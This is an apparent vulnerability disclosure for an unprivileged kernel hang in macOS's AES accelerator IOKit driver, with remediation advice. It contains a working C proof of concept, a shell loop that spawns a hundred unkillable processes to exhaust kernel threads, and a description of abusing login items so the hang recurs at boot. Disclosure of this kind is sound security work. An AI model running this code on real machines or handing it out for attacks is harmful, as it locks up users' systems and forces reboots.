# Unprivileged Uninterruptible Kernel Hang via IOAESAccelerator

## Summary

An unprivileged local process can open a UserClient on the `AppleS8000AESAccelerator` IOKit service and call `IOConnectCallScalarMethod` with selector 2. This causes the calling process to enter an uninterruptible kernel wait state (`STAT: U`), creating a zombie process that cannot be killed — even `SIGKILL` (kill -9) fails. The process persists until reboot.

No fork is required. A direct call from a single process is sufficient to trigger the hang. The process immediately becomes unkillable.

This was confirmed on two separate machines with different Apple Silicon chips: A18 Pro (t8140) and M5 (T8142).

## Affected Products

- macOS 26.3.2 (25D2140) — MacBook Neo (Mac17,5, A18 Pro / t8140)
- macOS 26.3.1 (25D2128) — MacBook Air M5 (T8142)
- Likely all macOS systems with Apple Silicon — the AES accelerator is a universal component

iOS devices share the same IOKit driver, but the iOS app sandbox blocks `IOServiceOpen` on this service. iOS applicability from a sandboxed app context was not confirmed.

## Reproduction

### Environment

- Any Mac with Apple Silicon running macOS 26
- Unprivileged user account, no entitlements needed

### Minimal Proof of Concept

Save as `aes_hang.c`:

```c
#include <IOKit/IOKitLib.h>

// WARNING: This will create an unkillable process requiring reboot to clear.
int main() {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("AppleS8000AESAccelerator"));
    io_connect_t conn;
    IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);

    uint64_t out = 0;
    uint32_t cnt = 1;
    IOConnectCallScalarMethod(conn, 2, NULL, 0, &out, &cnt);
    // Never reaches here — process is in uninterruptible state
    return 0;
}
```

Compile and run:
```bash
clang -framework IOKit -o aes_hang aes_hang.c
./aes_hang
```

The process will hang immediately. From another terminal:

```bash
# Verify the process is in uninterruptible state
ps aux | grep aes_hang
# Shows STAT: U (uninterruptible wait)

# Attempt to kill — this will fail
kill -9 $(pgrep aes_hang)
# Process remains

# Only a reboot clears the zombie
```

### Key Detail: No Fork Required

Multi-model consensus (across Codex, Gemini, and Copilot review) initially suggested this vulnerability required forking to observe the unkillable behavior. This was incorrect. A direct call from a single process enters the uninterruptible state. The calling process itself becomes the unkillable zombie.

## Root Cause

### IOKit Service Access

`AppleS8000AESAccelerator` does not require any entitlements for `IOServiceOpen`. It is one of the 240+ IOKit UserClients accessible from unprivileged processes on macOS (only 7 of 247 discovered UserClients enforce entitlement checks).

### Uninterruptible Kernel Wait

When selector 2 is called via `IOConnectCallScalarMethod`, the kernel enters a code path in the AES accelerator driver that waits for a hardware completion event. The wait is performed with an uninterruptible flag (analogous to `TASK_UNINTERRUPTIBLE` in Linux). Because the hardware operation never completes (the request is malformed or unexpected from userspace), the thread blocks indefinitely in kernel space.

Uninterruptible waits cannot be interrupted by signals, including `SIGKILL`. The process appears as state `U` in `ps` output and cannot be terminated by any userspace mechanism. Only a system reboot clears the stuck thread.

### Why This Is a Vulnerability

Legitimate hardware drivers may use uninterruptible waits for brief hardware I/O operations. However:

1. The wait has **no timeout** — it blocks forever if the hardware never responds
2. The service is **accessible without entitlements** — any process can trigger it
3. There is **no input validation** on selector 2 — the driver does not verify that the caller has a valid AES operation in progress
4. Each invocation consumes a **kernel thread permanently** until reboot

## Resource Exhaustion

An attacker can repeatedly spawn processes that call selector 2, each consuming a kernel thread. While each individual zombie is a minor resource leak, spawning hundreds would degrade system performance and could exhaust kernel thread pools.

```bash
# Spawn 100 unkillable zombies (each consumes a kernel thread)
for i in $(seq 1 100); do ./aes_hang & done
```

## Cross-Platform Confirmation

| Machine | Chip | macOS | Result |
|---------|------|-------|--------|
| MacBook Neo | A18 Pro (t8140) | 26.3.2 (25D2140) | Unkillable zombie confirmed |
| MacBook Air M5 | M5 (T8142) | 26.3.1 (25D2128) | Unkillable zombie confirmed |

The identical behavior on two different chip families confirms this is a driver-level issue, not a chip-specific hardware bug.

## Impact

- **Availability:** Each invocation creates a permanent unkillable process consuming kernel resources. Reboot required to clear.
- **Resource exhaustion:** Repeated invocations can degrade system performance by consuming kernel threads.
- **Privileges required:** None
- **User interaction:** None
- **Login item abuse:** A malicious login item could spawn unkillable zombies on every boot, progressively degrading system performance and requiring the user to remove the login item from Recovery Mode.
- **CVSS 3.1:** AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H — Score: 7.5 (High)

## Suggested Remediation

1. **Add a timeout to the kernel wait.** The AES accelerator driver should use an interruptible wait with a reasonable timeout (e.g., 5 seconds). If the hardware does not respond, return an error to the caller instead of blocking forever.
2. **Validate selector 2 inputs.** Before entering the hardware wait path, verify that the caller has set up a valid AES operation context. Reject calls with no pending operation.
3. **Require entitlements for IOServiceOpen.** The AES accelerator handles cryptographic operations and should not be accessible to arbitrary unprivileged processes. Require a private Apple entitlement (e.g., `com.apple.private.iokit.aes-accelerator`).
4. **Use interruptible waits.** Replace the uninterruptible wait with an interruptible variant so that `SIGKILL` can terminate the process even if the hardware operation is pending.

## Attachments

- `aes_hang.c` — Minimal PoC (creates unkillable process)
